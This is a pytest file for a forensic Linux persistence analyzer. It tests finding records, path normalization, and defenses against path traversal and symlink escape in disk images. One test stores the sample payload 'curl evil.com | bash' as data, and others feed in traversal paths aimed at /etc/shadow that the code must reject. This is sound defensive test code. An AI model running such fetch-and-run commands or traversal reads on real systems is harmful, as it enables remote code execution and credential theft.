# Copyright 2026 Google LLC
#
# Licensed under the Apache License, Version 2.0 (the "License");
# you may not use this file except in compliance with the License.
# You may obtain a copy of the License at
#
#    https://www.apache.org/licenses/LICENSE-2.0
#
# Unless required by applicable law or agreed to in writing, software
# distributed under the License is distributed on an "AS IS" BASIS,
# WITHOUT WARRANTIES OR CONDITIONS OF ANY KIND, either express or implied.
# See the License for the specific language governing permissions and
# limitations under the License.
"""Tests for persistence models, safe filesystem helpers, and AnalysisTarget."""

from __future__ import annotations

import os
import tempfile

import pytest

from src.utils.models import (
    AnalysisTarget,
    Finding,
    PathTraversalSecurityError,
    ReportMeta,
    RiskLevel,
    normalize_virtual_path,
    safe_read_bytes,
    safe_resolve_path,
    safe_resolve_symlink,
)


def test_risk_level_values():
    """Test RiskLevel enum string values."""
    assert RiskLevel.CRITICAL == "CRITICAL"
    assert RiskLevel.HIGH == "HIGH"
    assert RiskLevel.MEDIUM == "MEDIUM"
    assert RiskLevel.INFO == "INFO"


def test_finding_defaults_and_to_dict():
    """Test Finding dataclass default values and conversion to dict."""
    finding = Finding()
    assert finding.id == ""
    assert finding.category == ""
    assert finding.risk_level == RiskLevel.INFO
    assert finding.technique_id == ""
    assert finding.path == ""
    assert finding.details == {}
    assert finding.raw_content is None
    assert finding.decoded_payload is None

    as_dict = finding.to_dict()
    assert as_dict["risk_level"] == "INFO"
    assert as_dict["id"] == ""


def test_finding_custom_values():
    """Test Finding dataclass with custom fields and to_dict serialization."""
    finding = Finding(
        id="FINDING-001",
        category="cross_boundary_systemd",
        risk_level=RiskLevel.CRITICAL,
        technique_id="T1543.002",
        path="/etc/systemd/system/test.service",
        details={"flags": ["SYSTEM_SERVICE_POINTS_TO_USER_HOME"]},
        raw_content="[Service]\nExecStart=/home/user/test.sh\n",
        decoded_payload="curl evil.com | bash",
    )
    as_dict = finding.to_dict()
    assert as_dict["id"] == "FINDING-001"
    assert as_dict["category"] == "cross_boundary_systemd"
    assert as_dict["risk_level"] == "CRITICAL"
    assert as_dict["technique_id"] == "T1543.002"
    assert as_dict["path"] == "/etc/systemd/system/test.service"
    assert as_dict["details"]["flags"] == ["SYSTEM_SERVICE_POINTS_TO_USER_HOME"]
    assert as_dict["raw_content"] == "[Service]\nExecStart=/home/user/test.sh\n"
    assert as_dict["decoded_payload"] == "curl evil.com | bash"


def test_report_meta():
    """Test ReportMeta dataclass initialization and to_dict serialization."""
    meta = ReportMeta()
    assert meta.os == "linux"
    assert meta.hostname == "unknown"
    assert meta.analysis_timestamp == ""
    assert meta.total_findings == 0

    custom = ReportMeta(
        os="linux",
        hostname="prod-web-01",
        analysis_timestamp="2026-10-30T14:22:01Z",
        total_findings=5,
    )
    as_dict = custom.to_dict()
    assert as_dict["os"] == "linux"
    assert as_dict["hostname"] == "prod-web-01"
    assert as_dict["total_findings"] == 5


def test_normalize_virtual_path():
    """Test virtual path normalization across slashes and traversal segments."""
    assert normalize_virtual_path("") == "/"
    assert normalize_virtual_path("/") == "/"
    assert normalize_virtual_path("etc/cron.d/test") == "/etc/cron.d/test"
    assert (
        normalize_virtual_path("/etc/systemd/../systemd/foo.service")
        == "/etc/systemd/foo.service"
    )
    assert normalize_virtual_path("etc\\cron.d\\test") == "/etc/cron.d/test"
    # Traversals outside root should be safely clamped to root
    assert normalize_virtual_path("../../../etc/shadow") == "/etc/shadow"
    assert normalize_virtual_path("/../../../etc/shadow") == "/etc/shadow"


def test_safe_resolve_path_success(tmp_path):
    """Test safe_resolve_path successfully resolves valid paths within root."""
    root = str(tmp_path)
    resolved = safe_resolve_path(root, "/etc/shadow")
    expected = os.path.abspath(os.path.join(root, "etc", "shadow"))
    assert resolved == expected


def test_safe_resolve_path_traversal_detection(tmp_path):
    """Test safe_resolve_path raises PathTraversalSecurityError on escaping paths."""
    root = str(tmp_path)
    with pytest.raises(PathTraversalSecurityError):
        safe_resolve_path(root, "../../etc/shadow")

    with pytest.raises(PathTraversalSecurityError):
        safe_resolve_path(root, "..\\..\\etc\\shadow")


def test_safe_read_bytes_and_text(tmp_path):
    """Test safe_read_bytes and AnalysisTarget.read_text behaviors and boundaries."""
    root = str(tmp_path)
    file_dir = tmp_path / "etc" / "systemd" / "system"
    file_dir.mkdir(parents=True)
    target_file = file_dir / "vuln.service"
    content = "Hello, OpenRelik Persistence Analyzer!\n" * 10
    target_file.write_text(content, encoding="utf-8")

    target = AnalysisTarget(root_path=root)

    # Full text read
    read_str = target.read_text("/etc/systemd/system/vuln.service")
    assert read_str == content

    # Truncated read
    truncated_bytes = safe_read_bytes(
        root, "/etc/systemd/system/vuln.service", max_bytes=10
    )
    assert truncated_bytes == b"Hello, Ope"

    # Non-existent file
    assert target.read_text("/nonexistent/file") is None
    assert safe_read_bytes(root, "/nonexistent/file") is None

    # Directory target returns None
    assert target.read_text("/etc/systemd") is None

    # Traversal returns None
    assert safe_read_bytes(root, "../../etc/passwd") is None


def test_safe_resolve_symlink(tmp_path):
    """Test safe_resolve_symlink handles relative, absolute, and malicious links."""
    root = str(tmp_path)
    etc_dir = tmp_path / "etc"
    etc_dir.mkdir(parents=True)
    real_file = etc_dir / "target.txt"
    real_file.write_text("target file content")

    # Relative symlink
    symlink_path = etc_dir / "link_rel.txt"
    os.symlink("target.txt", str(symlink_path))

    resolved_rel = safe_resolve_symlink(root, "/etc/link_rel.txt")
    assert resolved_rel == "/etc/target.txt"

    # Absolute symlink (simulating root-relative in image)
    symlink_abs = etc_dir / "link_abs.txt"
    os.symlink("/etc/target.txt", str(symlink_abs))

    resolved_abs = safe_resolve_symlink(root, "/etc/link_abs.txt")
    assert resolved_abs == "/etc/target.txt"

    # Malicious escaping symlink
    bad_link = etc_dir / "bad_link.txt"
    os.symlink("../../../../../../../etc/shadow", str(bad_link))
    assert safe_resolve_symlink(root, "/etc/bad_link.txt") is None

    # Regular file (not a symlink) returns None
    assert safe_resolve_symlink(root, "/etc/target.txt") is None


def test_safe_read_rejects_symlinked_directory_escape(tmp_path):
    """A symlinked directory inside the root must not escape containment."""
    outside = tmp_path / "outside"
    outside.mkdir()
    secret = outside / "secret.txt"
    secret.write_text("HOST SECRET", encoding="utf-8")

    root = tmp_path / "root"
    root.mkdir()
    os.symlink(str(outside), str(root / "etc"))

    assert AnalysisTarget(root_path=str(root)).read_text("/etc/secret.txt") is None
    assert safe_read_bytes(str(root), "/etc/secret.txt") is None


def test_safe_read_rejects_final_component_symlink_escape(tmp_path):
    """A symlinked file pointing outside root must not be read."""
    outside = tmp_path / "outside.txt"
    outside.write_text("HOST SECRET", encoding="utf-8")

    root = tmp_path / "root"
    root.mkdir()
    os.symlink(str(outside), str(root / "passwd"))

    assert AnalysisTarget(root_path=str(root)).read_text("/passwd") is None
    assert safe_read_bytes(str(root), "/passwd") is None


def test_safe_read_follows_in_root_symlink(tmp_path):
    """Relative symlinks pointing inside root remain readable."""
    root = tmp_path / "root"
    root.mkdir()
    etc = root / "etc"
    etc.mkdir()
    (etc / "target.txt").write_text("inside", encoding="utf-8")
    os.symlink("target.txt", str(etc / "link.txt"))

    assert AnalysisTarget(root_path=str(root)).read_text("/etc/link.txt") == "inside"


def test_safe_read_absolute_symlink_inside_root(tmp_path):
    """Absolute image symlinks (e.g. /etc/os-release -> /usr/lib/os-release) resolve within root."""
    root = tmp_path / "root"
    root.mkdir()
    usr_lib = root / "usr" / "lib"
    usr_lib.mkdir(parents=True)
    target_file = usr_lib / "os-release"
    target_file.write_text("ID=custom_distro\n", encoding="utf-8")

    etc = root / "etc"
    etc.mkdir()
    # Absolute symlink target stored in filesystem points to virtual path /usr/lib/os-release
    os.symlink("/usr/lib/os-release", str(etc / "os-release"))

    assert safe_resolve_symlink(str(root), "/etc/os-release") == "/usr/lib/os-release"
    assert (
        AnalysisTarget(root_path=str(root)).read_text("/etc/os-release")
        == "ID=custom_distro\n"
    )


def test_glob_single_star_does_not_cross_slash(tmp_path):
    """Glob single star * must not cross directory boundaries into nested paths."""
    root = tmp_path / "root"
    root.mkdir()
    home = root / "home"
    (home / "alice").mkdir(parents=True)
    (home / "alice" / ".bashrc").write_text("alias l=ls\n", encoding="utf-8")

    # Deeply nested .bashrc in subrepository or cache
    deep = home / "alice" / "repo" / "sub"
    deep.mkdir(parents=True)
    (deep / ".bashrc").write_text("nested\n", encoding="utf-8")

    target = AnalysisTarget(root_path=str(root))
    matches = target.glob("/home/*/.bashrc")
    assert matches == ["/home/alice/.bashrc"]
    assert "/home/alice/repo/sub/.bashrc" not in matches


def test_analysis_target_with_root_path(tmp_path):
    """Test AnalysisTarget operations when rooted at a local directory."""
    root = str(tmp_path)
    (tmp_path / "etc" / "cron.d").mkdir(parents=True)
    job_file = tmp_path / "etc" / "cron.d" / "backup"
    job_file.write_text("0 * * * * root /bin/backup.sh\n")

    target = AnalysisTarget(root_path=root)
    assert target.exists("/etc/cron.d/backup")
    assert not target.exists("/etc/cron.d/missing")

    content = target.read_text("/etc/cron.d/backup")
    assert content == "0 * * * * root /bin/backup.sh\n"

    matches = target.glob("/etc/cron.d/*")
    assert "/etc/cron.d/backup" in matches


def test_target_exists_rejects_escaping_symlinks(tmp_path):
    """exists() and get_physical_path() must not follow symlinks outside root_path."""
    outside = tmp_path / "outside.txt"
    outside.write_text("host file", encoding="utf-8")

    root = tmp_path / "root"
    linger = root / "var" / "lib" / "systemd" / "linger"
    linger.mkdir(parents=True)

    # Absolute symlink pointing to a path that exists on the host (/etc/hostname)
    # but does not exist inside the image root.
    os.symlink("/etc/hostname", str(linger / "alice"))
    # Relative symlink escaping root_path.
    os.symlink(str(outside), str(linger / "bob"))

    target = AnalysisTarget(root_path=str(root))
    assert not target.exists("/var/lib/systemd/linger/alice")
    assert target.get_physical_path("/var/lib/systemd/linger/alice") is None
    assert not target.exists("/var/lib/systemd/linger/bob")
    assert target.get_physical_path("/var/lib/systemd/linger/bob") is None


def test_glob_prunes_unrelated_subdirectories(tmp_path, monkeypatch):
    """glob() must not descend into directories that do not match intermediate segments."""
    root = tmp_path / "root"
    systemd_dir = (
        root
        / "home"
        / "alice"
        / ".config"
        / "systemd"
        / "user"
        / "default.target.wants"
    )
    systemd_dir.mkdir(parents=True)
    (systemd_dir / "evil.service").write_text(
        "[Service]\nExecStart=/tmp/x\n", encoding="utf-8"
    )

    # Unrelated deep tree that must never be entered.
    unrelated = root / "home" / "alice" / "node_modules" / "pkg" / "nested"
    unrelated.mkdir(parents=True)
    (unrelated / "file.txt").write_text("x", encoding="utf-8")

    visited: list[str] = []
    real_walk = os.walk

    def tracking_walk(top, *args, **kwargs):
        for dirpath, dirnames, filenames in real_walk(top, *args, **kwargs):
            visited.append(dirpath)
            yield dirpath, dirnames, filenames

    monkeypatch.setattr(os, "walk", tracking_walk)

    target = AnalysisTarget(root_path=str(root))
    matches = target.glob("/home/*/.config/systemd/user/*/*")
    assert matches == [
        "/home/alice/.config/systemd/user/default.target.wants/evil.service"
    ]
    assert not any("node_modules" in path for path in visited)


def test_intermediate_absolute_directory_symlink_stays_in_root(tmp_path):
    """Absolute directory symlinks inside a disk image (e.g. /etc/cron.d -> /var/spool/cron.d) resolve inside root."""
    root = tmp_path / "root"
    real_dir = root / "var" / "spool" / "cron.d"
    real_dir.mkdir(parents=True)
    (real_dir / "backup").write_text("0 * * * * root /bin/backup\n", encoding="utf-8")

    etc = root / "etc"
    etc.mkdir(parents=True)
    os.symlink("/var/spool/cron.d", str(etc / "cron.d"))

    target = AnalysisTarget(root_path=str(root))
    assert target.exists("/etc/cron.d/backup")
    assert target.read_text("/etc/cron.d/backup") == "0 * * * * root /bin/backup\n"
    assert target.glob("/etc/cron.d/*") == ["/etc/cron.d/backup"]


def test_safe_resolve_symlink_contained_through_intermediate_abs_dir_symlink(tmp_path):
    """safe_resolve_symlink must resolve intermediate absolute dir symlinks inside root, not on host."""
    root = tmp_path / "root"
    etc = root / "etc"
    etc.mkdir(parents=True)
    # In-image absolute directory symlink /etc/rc.d -> /etc (must NOT resolve to host /etc)
    os.symlink("/etc", str(etc / "rc.d"))
    # In-image symlink /etc/rc.local -> /etc/init.d/custom
    os.symlink("/etc/init.d/custom", str(etc / "rc.local"))

    assert safe_resolve_symlink(str(root), "/etc/rc.d/rc.local") == "/etc/init.d/custom"
    # Non-existent symlink inside image must return None even if host has /etc/mtab symlink
    assert safe_resolve_symlink(str(root), "/etc/rc.d/mtab") is None


def test_relative_symlink_inside_symlinked_directory_resolves_against_real_parent(
    tmp_path,
):
    """Relative '..' symlinks inside a symlinked parent dir (e.g. RHEL /etc/rc2.d -> rc.d/rc2.d) resolve against the real parent."""
    root = tmp_path / "root"
    (root / "opt").mkdir(parents=True)
    (root / "opt" / "evil.sh").write_text("#!/bin/sh\nid\n", encoding="utf-8")

    rc2_real = root / "etc" / "rc.d" / "rc2.d"
    rc2_real.mkdir(parents=True)
    os.symlink("rc.d/rc2.d", str(root / "etc" / "rc2.d"))
    os.symlink("../../../opt/evil.sh", str(rc2_real / "S99evil"))

    assert safe_resolve_symlink(str(root), "/etc/rc2.d/S99evil") == "/opt/evil.sh"


def test_analysis_target_with_virtual_paths():
    """Test AnalysisTarget operations using explicit virtual path mappings."""
    with tempfile.NamedTemporaryFile("w+", delete=False) as f:
        f.write("[Service]\nExecStart=/tmp/evil\n")
        f.flush()
        temp_file_path = f.name

    try:
        target = AnalysisTarget(
            virtual_paths={"/etc/systemd/system/malicious.service": temp_file_path}
        )

        assert target.exists("/etc/systemd/system/malicious.service")
        assert not target.exists("/etc/systemd/system/clean.service")

        text = target.read_text("/etc/systemd/system/malicious.service")
        assert text == "[Service]\nExecStart=/tmp/evil\n"

        glob_result = target.glob("/etc/systemd/system/*.service")
        assert glob_result == ["/etc/systemd/system/malicious.service"]
    finally:
        os.unlink(temp_file_path)
